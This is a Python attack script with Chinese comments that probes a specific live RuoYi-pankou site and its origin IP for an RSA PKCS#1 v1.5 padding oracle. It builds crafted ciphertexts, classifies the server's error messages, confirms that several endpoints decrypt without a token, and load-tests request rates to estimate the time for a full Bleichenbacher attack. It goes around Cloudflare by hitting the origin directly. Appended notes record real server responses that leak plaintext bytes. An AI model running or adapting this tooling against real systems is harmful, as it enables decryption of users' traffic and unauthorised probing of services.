#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RuoYi-pankou 信封 RSA PKCS#1 v1.5 填充预言机（合并版）
覆盖：① 边界测绘 ② 同态一致性校验 ③ 跨端点/免 token 判定 ④ 吞吐测量

用法：
  python3 pankou_rsa_oracle.py --host b.cc --origin 34.125.18.24            # 免 CF 源站（推荐）
  python3 pankou_rsa_oracle.py --host b.cc                                  # 走 CF 边缘
  python3 pankou_rsa_oracle.py --host b.cc --origin 34.125.18.24 --conc 12  # 吞吐压测

依赖：pip install requests pycryptodome
注意：脚本强制 trust_env=False（不走系统代理），否则代理页会造成假 200。
"""
import argparse, base64, os, statistics, threading, time
import requests, urllib3
from Crypto.PublicKey import RSA
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

urllib3.disable_warnings()

def build_session(args):
    if args.origin:
        base = f"http://{args.origin}"            # 源站常见 80 明文；https 源站改 https 并保留 Host
    else:
        base = f"https://{args.host}"
    api = base + "/ruoyi-pankou"
    h = {"Content-Type": "application/json",
         "Accept": "application/json, text/plain, */*",
         "Host": args.host,
         "Origin": f"https://{args.host}",
         "Referer": f"https://{args.host}/register",
         "User-Agent": os.environ.get("ARTEX_UA", "Mozilla/5.0")}
    s = requests.Session(); s.trust_env = False
    return s, base, api, h

def get_pub(s, base, h):
    """优先走接口拿公钥；失败则回退前端 bundle 内嵌 PEM"""
    try:
        r = s.get(base + "/ruoyi-pankou/login/public-key", headers=h, verify=False, timeout=20)
        pem = r.json()["publicKey"]
        print(f"[i] public-key via API: {r.status_code}, {len(pem)}B")
        return pem
    except Exception as e:
        print(f"[!] public-key API failed: {e}; 请手动填入前端 bundle 的内嵌 PEM")
        raise

def pkcs1_block(nb, payload=b"", ps_len=None, btype=2, sep=True, filler=b"A"):
    """构造 00||btype||PS||00||payload，整块补满 nb 字节"""
    if ps_len is None:
        ps_len = nb - 3 - len(payload)
    rest = nb - 2 - ps_len - (1 if sep else 0)
    if rest < len(payload):
        raise ValueError("payload too long")
    payload = payload + filler * (rest - len(payload))
    ps = bytes((i % 254) + 1 for i in range(ps_len))      # 全非零
    b = bytes([0x00, btype]) + ps + (b"\x00" if sep else b"") + payload
    assert len(b) == nb, len(b)
    return b

def raw_rsa(n, e, nb, m):
    """裸 RSA 公钥运算：完全控制服务端解密后的明文块"""
    return base64.b64encode(pow(int.from_bytes(m, "big"), e, n).to_bytes(nb, "big")).decode()

def valid_pad(nb, x):
    """离线 PKCS#1 v1.5 谓词"""
    b = x.to_bytes(nb, "big")
    if b[0] != 0x00 or b[1] != 0x02:
        return False
    try:
        sep = b.index(0x00, 2)
    except ValueError:
        return False
    return (sep - 2) >= 8

def classify(t):
    if "Decryption error" in t:                     return "PAD_BAD"
    if "Illegal base64 character" in t:             return "PAD_OK_B64ERR"   # 回显明文首字节
    if "Given final block not properly padded" in t: return "PAD_OK_AESBAD"
    if "Input byte array has incorrect ending byte" in t: return "PAD_OK_B64LEN"
    if "Wrong IV length" in t:                      return "PAD_OK_IVERR"
    if "encryptedResp" in t:                        return "PAD_OK_SUCCESS"
    return "OTHER"

def send(s, api, h, path, ek, plaintext=b'{"userid":"x"}', timeout=30):
    k, iv = os.urandom(16), os.urandom(16)
    data = base64.b64encode(AES.new(k, AES.MODE_CBC, iv).encrypt(pad(plaintext, 16))).decode()
    body = {"encryptedKey": ek, "encryptedData": data,
            "iv": base64.b64encode(iv).decode()}          # iv 必须 16B
    t0 = time.time()
    r = s.post(api + path, json=body, headers=h, verify=False, timeout=timeout)
    return {"cls": classify(r.text), "ms": round((time.time() - t0) * 1000),
            "http": r.status_code, "body": r.text[:220]}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="SNI/Host 用的真实域名，如 b.cc")
    ap.add_argument("--origin", help="免 CF 源站 IP（可选），如 34.125.18.24")
    ap.add_argument("--path", default="/login/validLogin", help="oracle 端点")
    ap.add_argument("--conc", type=int, default=0, help=">0 时做吞吐压测")
    ap.add_argument("--secs", type=int, default=15)
    args = ap.parse_args()

    s, base, api, h = build_session(args)
    print(f"[i] channel: {base}  Host: {args.host}")
    n = e = nb = None
    pem = get_pub(s, base, h)
    key = RSA.importKey(pem); n, e = key.n, key.e
    nb = (n.bit_length() + 7) // 8
    import hashlib
    der = key.public_key().export_key("DER")
    print(f"[i] modulus {n.bit_length()}bit / {nb}B  e={e}  DER_SHA256={hashlib.sha256(der).hexdigest()}")
    print("[i] 先在此比对前端 bundle 内嵌公钥的 DER SHA256，不一致说明取错了实例")

    # --- A. 分支测绘 ------------------------------------------------------
    print("\n== A. 边界测绘 ==")
    K = os.urandom(16)
    P = base64.b64encode(K)                                # 24B base64 -> 解密后 16B AES key
    cases = [
        ("A0_valid_ps_default", pkcs1_block(nb, P)),
        ("A1_valid_payload_b64bad", pkcs1_block(nb, b"????")),
        ("A2_ps8_boundary", pkcs1_block(nb, P, ps_len=8)),
        ("A3_ps7_boundary", pkcs1_block(nb, P, ps_len=7)),
        ("A4_btype01", pkcs1_block(nb, P, btype=1)),
        ("A5_no_separator", pkcs1_block(nb, P, sep=False)),
    ]
    for name, blk in cases:
        r = send(s, api, h, args.path, raw_rsa(n, e, nb, blk))
        print(f"  [{name:<24}] {r['cls']:<15} http={r['http']} {r['ms']}ms :: {r['body'][:120]}")
        time.sleep(0.3)

    # --- B. 同态一致性校验 ------------------------------------------------
    print("\n== B. 同态一致性（服务端判定 must == 离线谓词）==")
    payload = base64.b64encode(os.urandom(16))
    ps_len = nb - 3 - len(payload)
    EM = b"\x00\x02" + bytes((i % 254) + 1 for i in range(ps_len)) + b"\x00" + payload
    m0 = int.from_bytes(EM, "big"); c0 = pow(m0, e, n)
    hits, miss, sval = [], [], 2
    while (len(hits) < 4 or len(miss) < 8) and sval < 400000:
        if valid_pad(nb, (m0 * sval) % n):
            if len(hits) < 4:
                hits.append(sval)
        elif len(miss) < 8:
            miss.append(sval)
        sval += 1
    match = tot = 0
    for sv, expect in [(x, "PAD_OK") for x in hits] + [(x, "PAD_BAD") for x in miss]:
        cs = (c0 * pow(sv, e, n)) % n
        r = send(s, api, h, args.path, base64.b64encode(cs.to_bytes(nb, "big")).decode())
        ok = (r["cls"] == "PAD_BAD") if expect == "PAD_BAD" else (r["cls"] != "PAD_BAD")
        match += ok; tot += 1
        print(f"  s={sv} expect={expect} got={r['cls']} {'MATCH' if ok else 'MISMATCH'}")
        time.sleep(0.3)
    print(f"[=] 同态一致性 {match}/{tot}")

    # --- C. 跨端点：解密是否先于鉴权（不带 token）-------------------------
    print("\n== C. 跨端点 / 免 token ==")
    bad_ek = raw_rsa(n, e, nb, pkcs1_block(nb, P, ps_len=7))
    ok_ek  = raw_rsa(n, e, nb, pkcs1_block(nb, P))
    for path in ["/login/validLogin", "/login/getRegisterCode", "/login/getServeTime",
                 "/pkuser/getInfo", "/pkuser/childUsers"]:
        a = send(s, api, h, path, bad_ek)
        b = send(s, api, h, path, ok_ek)
        verdict = "ORACLE" if (a["cls"] == "PAD_BAD" and b["cls"] != "PAD_BAD") else "no-oracle"
        print(f"  [{path:<26}] pad_bad={a['cls']:<14} pad_ok={b['cls']:<14} -> {verdict}")
        time.sleep(0.3)

    # --- D. 吞吐 ----------------------------------------------------------
    if args.conc > 0:
        print(f"\n== D. 吞吐压测 N={args.conc} {args.secs}s ==")
        pad_bad = raw_rsa(n, e, nb, pkcs1_block(nb, P, ps_len=7))
        cnt = [0]; err = [0]; lock = threading.Lock(); stop = time.time() + args.secs
        def worker():
            while time.time() < stop:
                try:
                    r = send(s, api, h, args.path, pad_bad)
                    with lock:
                        cnt[0] += 1
                        if r["cls"] != "PAD_BAD":
                            err[0] += 1
                except Exception:
                    with lock:
                        err[0] += 1
        ths = [threading.Thread(target=worker) for _ in range(args.conc)]
        t0 = time.time()
        [t.start() for t in ths]; [t.join() for t in ths]
        dur = time.time() - t0
        print(f"  {cnt[0]} req / {dur:.2f}s = {cnt[0]/dur:.2f} rps, 非 PAD_BAD/异常 {err[0]}")
        print(f"  full Bleichenbacher ~1e6 queries ≈ {1e6/(cnt[0]/dur)/3600:.1f} h")

if __name__ == "__main__":
    main()


# ============================ 实测回显摘录（b.cc / 免 CF 源站） ============================
# 0) 公钥：GET /ruoyi-pankou/login/public-key -> 200, 474B
#    {"publicKey":"-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAhBX3EFtK...\n-----END PUBLIC KEY-----"}
#    2048bit e=65537，DER SHA256=93119db1f95a2f0997e2d5a0278b6f46f42ec641dde502db9352ec7f581edfe3
#    （与前端 bundle 硬编码公钥逐字节相同）
#
# 1) PS=7（非法）：
#    {"msg":"javax.crypto.BadPaddingException: Decryption error","code":500}
# 2) PS>=8 且 payload 为 "????"（合法）：
#    {"msg":"java.lang.IllegalArgumentException: Illegal base64 character 3f","code":500}
#    XX 就是解密后明文首字节；payload 0x7f -> "...character 7f"
# 3) btype=0x01 / 无 0x00 分隔符 -> Decryption error
# 4) iv 8B -> {"msg":"java.security.InvalidAlgorithmParameterException: Wrong IV length: must be 16 bytes long","code":500}
# 5) 同态：s=33749/168739/219360/236234/253108 合法、s=2..9 非法 -> 13/13 与离线谓词一致
# 6) 跨端点（无 token）：/login/getRegisterCode、/login/getServeTime、/pkuser/getInfo、/pkuser/childUsers
#    全部出 PAD_BAD / PAD_OK 双分支 -> RSA 解密先于业务鉴权
# 7) 吞吐：源站 N=1/3/6/12 = 3.03/7.63/18.36/31.58 rps（15s 484 次，全 200，无 429）；
#    CF 边缘约 2.4 rps。两信道同 block 响应体 md5 一致（5b643defe8a005adcdb65346ea311e33 等）。
# 8) 无密文来源：响应 encryptedResp 用客户端 AES key 加密（可自解），服务端不签发 RSA 密文；
#    validLogin 兜底错误为跨会话恒定 96B 密文（md5 45015b1a22de3ef6...），非 256B RSA 密文，不能喂 oracle。
#    => 当前只能算"可用的解密谓词 + 明文首字节泄露"，按低危记录。